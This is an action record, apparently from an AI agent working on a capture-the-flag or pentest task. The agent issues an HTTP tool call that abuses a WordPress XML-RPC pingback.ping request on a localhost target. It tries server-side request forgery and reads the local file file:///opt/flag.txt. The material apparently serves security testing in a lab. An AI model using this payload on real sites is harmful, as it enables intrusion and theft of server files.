# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":4,"packet":"POST /xmlrpc.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: text/xml\r\n\r\n\u003c?xml version=\"1.0\"?\u003e\n\u003cmethodCall\u003e\n\u003cmethodName\u003epingback.ping\u003c/methodName\u003e\n\u003cparams\u003e\n\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003e{{params(src)}}\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\n\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003ehttp://localhost/?p=1\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\n\u003c/params\u003e\n\u003c/methodCall\u003e","variables":{"src":["http://127.0.0.1:32828/?p=1","file:///opt/flag.txt","http://localhost/?p=2","http://127.0.0.1:32828/?s=flag"]}},"identifier":"pingback_ssrf"}
```

